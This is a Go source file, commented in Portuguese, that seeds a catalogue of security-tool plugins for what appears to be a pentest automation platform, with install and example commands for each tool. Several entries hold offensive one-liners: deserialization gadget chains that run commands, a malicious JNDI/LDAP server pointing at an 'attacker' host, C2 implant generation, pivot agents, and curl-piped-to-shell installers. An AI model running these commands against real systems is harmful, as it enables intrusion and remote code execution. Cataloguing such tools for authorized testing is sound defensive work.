package store

import "time"

// pluginCatVer é a versão do catálogo embutido. Ao subir, builtins já gravados têm
// os campos de catálogo (repo, descrição, install, invoke, ...) atualizados na
// próxima inicialização, PRESERVANDO o enabled escolhido pelo operador e o Created.
const pluginCatVer = 1

// builtinPlugins é o catálogo embutido: todas as ferramentas/fontes sugeridas,
// cada uma com a página do GitHub. O ID é um slug estável (idempotência do seed).
// Enabled aqui é o PADRÃO de fábrica: o núcleo enxuto, seguro e de alto valor (Go,
// recon/segredos/SCA, referências) já vem ligado; o que é ofensivo, pesado, exige
// GPU/credenciais ou foge do foco web/rede vem desligado (opt-in pelo operador).
var builtinPlugins = []Plugin{
	// ----- Recon / superfície (ProjectDiscovery + afins) -----
	{
		ID: "subfinder", Name: "subfinder", Category: "recon", Domain: "recon",
		Description: "Enumeração passiva de subdomínios a partir de dezenas de fontes.",
		Repo:        "https://github.com/projectdiscovery/subfinder",
		Language:    "Go", License: "MIT", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest",
		Invoke:  "subfinder -d alvo.com -silent | httpx -silent",
		Tags:    []string{"recon", "subdomain", "osint"},
	},
	{
		ID: "httpx", Name: "httpx", Category: "recon", Domain: "recon",
		Description: "Sonda HTTP: quais hosts respondem, título, tecnologia, status, CDN.",
		Repo:        "https://github.com/projectdiscovery/httpx",
		Language:    "Go", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest",
		Invoke:  "httpx -l hosts.txt -silent -title -tech-detect -status-code",
		Tags:    []string{"recon", "http", "fingerprint"},
	},
	{
		ID: "katana", Name: "katana", Category: "recon", Domain: "recon",
		Description: "Crawler rápido, com modo headless para apps com JavaScript.",
		Repo:        "https://github.com/projectdiscovery/katana",
		Language:    "Go", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/katana/cmd/katana@latest",
		Invoke:  "katana -u https://alvo -jc -silent",
		Tags:    []string{"recon", "crawler", "spider"},
	},
	{
		ID: "naabu", Name: "naabu", Category: "recon", Domain: "rede-infra",
		Description: "Scanner de portas rápido e confiável (SYN/CONNECT).",
		Repo:        "https://github.com/projectdiscovery/naabu",
		Language:    "Go", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/naabu/v2/cmd/naabu@latest",
		Invoke:  "naabu -host 10.0.0.1 -top-ports 1000 -silent",
		Tags:    []string{"recon", "portscan"},
	},
	{
		ID: "dnsx", Name: "dnsx", Category: "recon", Domain: "recon",
		Description: "Toolkit de DNS: resolve, valida wildcards, bruteforce e registros.",
		Repo:        "https://github.com/projectdiscovery/dnsx",
		Language:    "Go", License: "MIT", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest",
		Invoke:  "dnsx -l subs.txt -a -resp -silent",
		Tags:    []string{"recon", "dns"},
	},
	{
		ID: "tlsx", Name: "tlsx", Category: "recon", Domain: "recon",
		Description: "Coleta dados de TLS/certificado (SAN, CN, emissor) em escala.",
		Repo:        "https://github.com/projectdiscovery/tlsx",
		Language:    "Go", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install -v github.com/projectdiscovery/tlsx/cmd/tlsx@latest",
		Invoke:  "tlsx -l hosts.txt -san -cn -silent",
		Tags:    []string{"recon", "tls", "certificate"},
	},
	{
		ID: "gowitness", Name: "gowitness", Category: "recon", Domain: "recon",
		Description: "Screenshots de web em escala — triagem visual de centenas de hosts.",
		Repo:        "https://github.com/sensepost/gowitness",
		Language:    "Go", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install github.com/sensepost/gowitness@latest",
		Invoke:  "gowitness scan file -f hosts.txt --write-db",
		Tags:    []string{"recon", "screenshot"},
	},

	// ----- Active Directory -----
	{
		ID: "adalanche", Name: "Adalanche", Category: "ad", Domain: "active-directory",
		Description: "Grafo de caminho de ataque no AD (estilo BloodHound) em um binário Go.",
		Repo:        "https://github.com/lkarlslund/Adalanche",
		Language:    "Go", License: "Apache-2.0", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "baixe o binário em https://github.com/lkarlslund/Adalanche/releases",
		Invoke:  "adalanche collect activedirectory --domain dom.local --username u --password p; adalanche analyze",
		Tags:    []string{"active-directory", "graph", "bloodhound"},
	},
	{
		ID: "certipy", Name: "Certipy", Category: "ad", Domain: "active-directory",
		Description: "Enumeração e exploração de AD CS (ESC1–ESC16): pede cert, PKINIT→NT hash.",
		Repo:        "https://github.com/ly4k/Certipy",
		Language:    "Python", License: "MIT", Safety: "ofensivo-lab", Scope: "worker", Enabled: false,
		Install: "pipx install certipy-ad",
		Invoke:  "certipy find -u user@dom.local -p pass -dc-ip 10.0.0.1 -vulnerable",
		Tags:    []string{"active-directory", "adcs", "esc1"},
	},

	// ----- Segredos -----
	{
		ID: "trufflehog", Name: "TruffleHog", Category: "secrets", Domain: "config-exposicao",
		Description: "Varre segredos e VALIDA a credencial (testa a chave) em git, FS, S3, etc.",
		Repo:        "https://github.com/trufflesecurity/trufflehog",
		Language:    "Go", License: "AGPL-3.0", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "go install github.com/trufflesecurity/trufflehog/v3@latest",
		Invoke:  "trufflehog git file://. --only-verified",
		Tags:    []string{"secrets", "credentials"},
	},
	{
		ID: "gitleaks", Name: "gitleaks", Category: "secrets", Domain: "config-exposicao",
		Description: "Scanner de segredos em repositórios e histórico git.",
		Repo:        "https://github.com/gitleaks/gitleaks",
		Language:    "Go", License: "MIT", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "go install github.com/gitleaks/gitleaks/v8@latest",
		Invoke:  "gitleaks detect --source . -v",
		Tags:    []string{"secrets"},
	},

	// ----- Nuvem -----
	{
		ID: "cloudfox", Name: "CloudFox", Category: "cloud", Domain: "nuvem",
		Description: "Situational awareness e caminhos de ataque em nuvem (AWS/Azure/GCP).",
		Repo:        "https://github.com/BishopFox/cloudfox",
		Language:    "Go", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "go install github.com/BishopFox/cloudfox@latest",
		Invoke:  "cloudfox aws --profile perfil all-checks",
		Tags:    []string{"cloud", "aws", "attack-path"},
	},
	{
		ID: "prowler", Name: "Prowler", Category: "cloud", Domain: "nuvem",
		Description: "Postura/compliance de nuvem (550+ checks AWS, também Azure/GCP/K8s).",
		Repo:        "https://github.com/prowler-cloud/prowler",
		Language:    "Python", License: "Apache-2.0", Safety: "ativo", Scope: "worker", Enabled: false,
		Install: "pipx install prowler",
		Invoke:  "prowler aws",
		Tags:    []string{"cloud", "posture", "compliance"},
	},
	{
		ID: "scoutsuite", Name: "ScoutSuite", Category: "cloud", Domain: "nuvem",
		Description: "Auditoria multi-cloud (AWS/Azure/GCP) com relatório HTML.",
		Repo:        "https://github.com/nccgroup/ScoutSuite",
		Language:    "Python", License: "GPL-2.0", Safety: "ativo", Scope: "worker", Enabled: false,
		Install: "pipx install scoutsuite",
		Invoke:  "scout aws",
		Tags:    []string{"cloud", "audit"},
	},

	// ----- SCA / dependências / containers -----
	{
		ID: "trivy", Name: "Trivy", Category: "sca", Domain: "config-exposicao",
		Description: "SCA + varredura de imagens de container, FS e IaC por CVEs.",
		Repo:        "https://github.com/aquasecurity/trivy",
		Language:    "Go", License: "Apache-2.0", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh -s -- -b /usr/local/bin",
		Invoke:  "trivy fs --scanners vuln,secret,misconfig .",
		Tags:    []string{"sca", "container", "iac"},
	},
	{
		ID: "osv-scanner", Name: "osv-scanner", Category: "sca", Domain: "config-exposicao",
		Description: "Vulnerabilidades de dependências pela base OSV (Google).",
		Repo:        "https://github.com/google/osv-scanner",
		Language:    "Go", License: "Apache-2.0", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "go install github.com/google/osv-scanner/v2/cmd/osv-scanner@latest",
		Invoke:  "osv-scanner scan -r .",
		Tags:    []string{"sca", "dependencies"},
	},
	{
		ID: "grype", Name: "grype", Category: "sca", Domain: "config-exposicao",
		Description: "Varredura de vulnerabilidades em imagens de container e diretórios.",
		Repo:        "https://github.com/anchore/grype",
		Language:    "Go", License: "Apache-2.0", Safety: "recon", Scope: "worker", Enabled: true,
		Install: "curl -sSfL https://raw.githubusercontent.com/anchore/grype/main/install.sh | sh -s -- -b /usr/local/bin",
		Invoke:  "grype dir:.",
		Tags:    []string{"sca", "container"},
	},

	// ----- Desserialização (geradores de gadget) -----
	{
		ID: "ysoserial", Name: "ysoserial", Category: "deserial", Domain: "injecao",
		Description: "Gera cadeias de gadget para desserialização Java.",
		Repo:        "https://github.com/frohoff/ysoserial",
		Language:    "Java", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "baixe o jar em https://github.com/frohoff/ysoserial/releases",
		Invoke:  "java -jar ysoserial.jar CommonsCollections5 'id' | base64",
		Tags:    []string{"deserialization", "java", "gadget"},
	},
	{
		ID: "ysoserial-net", Name: "ysoserial.net", Category: "deserial", Domain: "injecao",
		Description: "Gera cadeias de gadget para desserialização .NET.",
		Repo:        "https://github.com/pwntester/ysoserial.net",
		Language:    ".NET", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "baixe em https://github.com/pwntester/ysoserial.net/releases (Windows)",
		Invoke:  "ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c 'cmd'",
		Tags:    []string{"deserialization", "dotnet", "gadget"},
	},
	{
		ID: "phpggc", Name: "PHPGGC", Category: "deserial", Domain: "injecao",
		Description: "Gera cadeias de gadget para desserialização PHP (Laravel, Symfony, ...).",
		Repo:        "https://github.com/ambionics/phpggc",
		Language:    "PHP", License: "Apache-2.0", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "git clone https://github.com/ambionics/phpggc",
		Invoke:  "./phpggc Laravel/RCE1 system id",
		Tags:    []string{"deserialization", "php", "gadget"},
	},
	{
		ID: "marshalsec", Name: "marshalsec", Category: "deserial", Domain: "injecao",
		Description: "Servidores JNDI/LDAP maliciosos e gadgets de marshalling (Java).",
		Repo:        "https://github.com/mbechler/marshalsec",
		Language:    "Java", Safety: "ofensivo-lab", Scope: "worker", Enabled: false,
		Install: "git clone https://github.com/mbechler/marshalsec && mvn -q clean package -DskipTests",
		Invoke:  "java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://attacker/#Exploit",
		Tags:    []string{"deserialization", "jndi", "java"},
	},

	// ----- API / parâmetros -----
	{
		ID: "kiterunner", Name: "kiterunner", Category: "api", Domain: "api",
		Description: "Descoberta de rotas de API a partir de wordlists de Swagger/OpenAPI.",
		Repo:        "https://github.com/assetnote/kiterunner",
		Language:    "Go", License: "AGPL-3.0", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "baixe em https://github.com/assetnote/kiterunner/releases (binário 'kr')",
		Invoke:  "kr scan https://alvo -w routes-large.kite",
		Tags:    []string{"api", "routes", "fuzzing"},
	},
	{
		ID: "arjun", Name: "Arjun", Category: "api", Domain: "api",
		Description: "Descoberta de parâmetros HTTP ocultos (GET/POST/JSON).",
		Repo:        "https://github.com/s0md3v/Arjun",
		Language:    "Python", License: "GPL-3.0", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "pipx install arjun",
		Invoke:  "arjun -u https://alvo/api/endpoint",
		Tags:    []string{"api", "parameters"},
	},
	{
		ID: "x8", Name: "x8", Category: "api", Domain: "api",
		Description: "Descoberta de parâmetros ocultos de alta velocidade (Rust).",
		Repo:        "https://github.com/Sh1Yo/x8",
		Language:    "Rust", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: true,
		Install: "cargo install x8",
		Invoke:  "x8 -u https://alvo -w params.txt",
		Tags:    []string{"api", "parameters"},
	},

	// ----- Pivot / túnel -----
	{
		ID: "ligolo-ng", Name: "ligolo-ng", Category: "pivot", Domain: "posexploracao",
		Description: "Pivot/túnel com interface TUN — mapeia a rede interna sem montar SOCKS.",
		Repo:        "https://github.com/nicocha30/ligolo-ng",
		Language:    "Go", License: "GPL-3.0", Safety: "ofensivo-lab", Scope: "worker", Enabled: false,
		Install: "baixe proxy+agent em https://github.com/nicocha30/ligolo-ng/releases",
		Invoke:  "ligolo-proxy -selfcert   # no atacante; no alvo: ligolo-agent -connect IP:11601",
		Tags:    []string{"pivot", "tunnel"},
	},

	// ----- C2 / pós-exploração -----
	{
		ID: "sliver", Name: "Sliver", Category: "c2", Domain: "posexploracao",
		Description: "Framework de C2/pós-exploração em Go, scriptável por gRPC.",
		Repo:        "https://github.com/BishopFox/sliver",
		Language:    "Go", License: "GPL-3.0", Safety: "ofensivo-lab", Scope: "worker", Enabled: false,
		Install: "curl https://sliver.sh/install | sudo bash",
		Invoke:  "sliver > generate --mtls IP --save implant; (no alvo) ./implant",
		Tags:    []string{"c2", "post-exploitation"},
	},

	// ----- Quebra de senha -----
	{
		ID: "hashcat", Name: "hashcat", Category: "crack", Domain: "acesso-identidade",
		Description: "Quebra de hashes em GPU (NetNTLM, Kerberos, bcrypt, ...), 300+ modos.",
		Repo:        "https://github.com/hashcat/hashcat",
		Language:    "C", License: "MIT", Safety: "ativo", Scope: "worker", Enabled: false,
		Install: "apt install hashcat  (ou binário em https://hashcat.net/hashcat/)",
		Invoke:  "hashcat -m 18200 asrep.hash wordlist.txt   # AS-REP roasting",
		Tags:    []string{"cracking", "gpu"},
	},

	// ----- Exploração -----
	{
		ID: "metasploit", Name: "Metasploit Framework", Category: "exploit", Domain: "posexploracao",
		Description: "Biblioteca enorme de módulos de exploração + índice como fonte de pistas.",
		Repo:        "https://github.com/rapid7/metasploit-framework",
		Language:    "Ruby", License: "BSD-3-Clause", Safety: "ofensivo-lab", Scope: "worker", Enabled: false,
		Install: "curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > /tmp/msfinstall && chmod +x /tmp/msfinstall && /tmp/msfinstall",
		Invoke:  "msfconsole -q -x 'search cve:2024; use <módulo>; set RHOSTS alvo; run'",
		Tags:    []string{"exploit", "modules"},
	},

	// ----- Conhecimento (ingestão nas bases) -----
	{
		ID: "payloadsallthethings", Name: "PayloadsAllTheThings", Category: "knowledge", Domain: "injecao",
		Description: "Coleção canônica de payloads e bypasses por classe — ingerir como knowledge.",
		Repo:        "https://github.com/swisskyrepo/PayloadsAllTheThings",
		License:     "MIT", Safety: "recon", Scope: "planner", Enabled: true,
		Install: "git clone https://github.com/swisskyrepo/PayloadsAllTheThings",
		Invoke:  "consultar/ingerir os payloads por categoria na base de conhecimento",
		Tags:    []string{"knowledge", "payloads"},
	},
	{
		ID: "internalallthethings", Name: "InternalAllTheThings", Category: "knowledge", Domain: "active-directory",
		Description: "Cheatsheets de AD e pentest interno — ingerir como knowledge.",
		Repo:        "https://github.com/swisskyrepo/InternalAllTheThings",
		License:     "MIT", Safety: "recon", Scope: "planner", Enabled: true,
		Install: "git clone https://github.com/swisskyrepo/InternalAllTheThings",
		Invoke:  "consultar/ingerir cheatsheets de AD/interno na base de conhecimento",
		Tags:    []string{"knowledge", "active-directory"},
	},
	{
		ID: "hacktricks", Name: "HackTricks", Category: "knowledge", Domain: "recon",
		Description: "Metodologia por serviço/porta — casa com os fatos de recon.",
		Repo:        "https://github.com/HackTricks-wiki/hacktricks",
		License:     "CC-BY-NC-SA-4.0", Safety: "recon", Scope: "planner", Enabled: true,
		Install: "git clone https://github.com/HackTricks-wiki/hacktricks",
		Invoke:  "consultar/ingerir a metodologia por serviço na base de conhecimento",
		Tags:    []string{"knowledge", "methodology"},
	},
	{
		ID: "waf-payload-collection", Name: "WAF-Payload-Collection", Category: "knowledge", Domain: "injecao",
		Description: "Templates nuclei + payloads para testar e furar WAF.",
		Repo:        "https://github.com/mgm-sp/WAF-Payload-Collection",
		Safety:      "ativo", Scope: "worker", Enabled: false,
		Install: "git clone https://github.com/mgm-sp/WAF-Payload-Collection",
		Invoke:  "nuclei -t WAF-Payload-Collection/nuclei -u https://alvo",
		Tags:    []string{"knowledge", "waf", "nuclei"},
	},
	{
		ID: "fuzzing-templates", Name: "fuzzing-templates", Category: "knowledge", Domain: "injecao",
		Description: "Templates de fuzzing/DAST para o nuclei (-dast).",
		Repo:        "https://github.com/projectdiscovery/fuzzing-templates",
		License:     "MIT", Safety: "ativo", Scope: "worker", Enabled: false,
		Install: "git clone https://github.com/projectdiscovery/fuzzing-templates",
		Invoke:  "nuclei -dast -t fuzzing-templates -u https://alvo",
		Tags:    []string{"knowledge", "dast", "nuclei"},
	},

	// ----- Inteligência (fontes de CVE/exploit) -----
	{
		ID: "nuclei-templates", Name: "nuclei-templates", Category: "intel", Domain: "config-exposicao",
		Description: "Repositório oficial de templates do nuclei — sincronizar para detecção nova.",
		Repo:        "https://github.com/projectdiscovery/nuclei-templates",
		License:     "MIT", Safety: "recon", Scope: "both", Enabled: true,
		Install: "nuclei -update-templates   (grava em /app/data/nuclei-templates)",
		Invoke:  "nuclei -u https://alvo   # usa os templates sincronizados",
		Tags:    []string{"intel", "nuclei", "templates"},
	},
	{
		ID: "advisory-database", Name: "GitHub Advisory Database", Category: "intel", Domain: "config-exposicao",
		Description: "Base de GHSA (avisos de segurança) como fonte de pistas para o intel.",
		Repo:        "https://github.com/github/advisory-database",
		License:     "CC-BY-4.0", Safety: "recon", Scope: "planner", Enabled: false,
		Install: "git clone https://github.com/github/advisory-database",
		Invoke:  "cadastrar como fonte na aba Inteligência / consultar por framework",
		Tags:    []string{"intel", "ghsa", "cve"},
	},
	{
		ID: "exploitdb", Name: "Exploit-DB", Category: "intel", Domain: "config-exposicao",
		Description: "Espelho do Exploit-DB (searchsploit) como fonte de exploits conhecidos.",
		Repo:        "https://github.com/offensive-security/exploitdb",
		License:     "GPL-2.0", Safety: "recon", Scope: "planner", Enabled: false,
		Install: "git clone https://github.com/offensive-security/exploitdb",
		Invoke:  "searchsploit <produto> <versão>   # pista, não prova",
		Tags:    []string{"intel", "exploit"},
	},

	// ----- Mobile (fora do foco atual; opt-in) -----
	{
		ID: "mobsf", Name: "MobSF", Category: "mobile", Domain: "mobile",
		Description: "Análise estática/dinâmica de apps Android/iOS.",
		Repo:        "https://github.com/MobSF/Mobile-Security-Framework-MobSF",
		Language:    "Python", License: "GPL-3.0", Safety: "recon", Scope: "worker", Enabled: false,
		Install: "docker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf",
		Invoke:  "subir o MobSF e enviar o APK/IPA pela API/UI",
		Tags:    []string{"mobile", "sast"},
	},
	{
		ID: "apkleaks", Name: "apkleaks", Category: "mobile", Domain: "mobile",
		Description: "Extrai URIs, endpoints e segredos de um APK.",
		Repo:        "https://github.com/dwisiswant0/apkleaks",
		Language:    "Python", License: "MIT", Safety: "recon", Scope: "worker", Enabled: false,
		Install: "pipx install apkleaks",
		Invoke:  "apkleaks -f app.apk",
		Tags:    []string{"mobile", "secrets"},
	},
	{
		ID: "jadx", Name: "jadx", Category: "mobile", Domain: "mobile",
		Description: "Decompilador de APK/DEX para Java legível.",
		Repo:        "https://github.com/skylot/jadx",
		Language:    "Java", License: "Apache-2.0", Safety: "recon", Scope: "worker", Enabled: false,
		Install: "baixe em https://github.com/skylot/jadx/releases",
		Invoke:  "jadx -d saida/ app.apk",
		Tags:    []string{"mobile", "decompiler"},
	},
}

// SeedCatalog garante que todo plugin do catálogo embutido exista no store, sem
// duplicar e preservando a escolha enabled/disabled do operador. Builtins de uma
// versão de catálogo mais antiga têm os metadados atualizados (menos o enabled).
func (ps *PluginStore) SeedCatalog() {
	ps.mu.Lock()
	defer ps.mu.Unlock()
	idx := map[string]*Plugin{}
	for _, p := range ps.items {
		idx[p.ID] = p
	}
	now := time.Now().Format(time.RFC3339)
	changed := false
	for _, c := range builtinPlugins {
		c.Builtin = true
		c.CatVer = pluginCatVer
		c.Scope = normScope(c.Scope)
		c.Category = normPluginCategory(c.Category)
		if ex, ok := idx[c.ID]; ok {
			if ex.Builtin && ex.CatVer < pluginCatVer {
				enabled, created := ex.Enabled, ex.Created
				*ex = c
				ex.Enabled = enabled
				ex.Created = created
				ex.Updated = now
				changed = true
			}
			continue
		}
		cp := c
		cp.Created = now
		cp.Updated = now
		ps.items = append(ps.items, &cp)
		idx[cp.ID] = &cp
		changed = true
	}
	if changed {
		ps.save()
	}
}
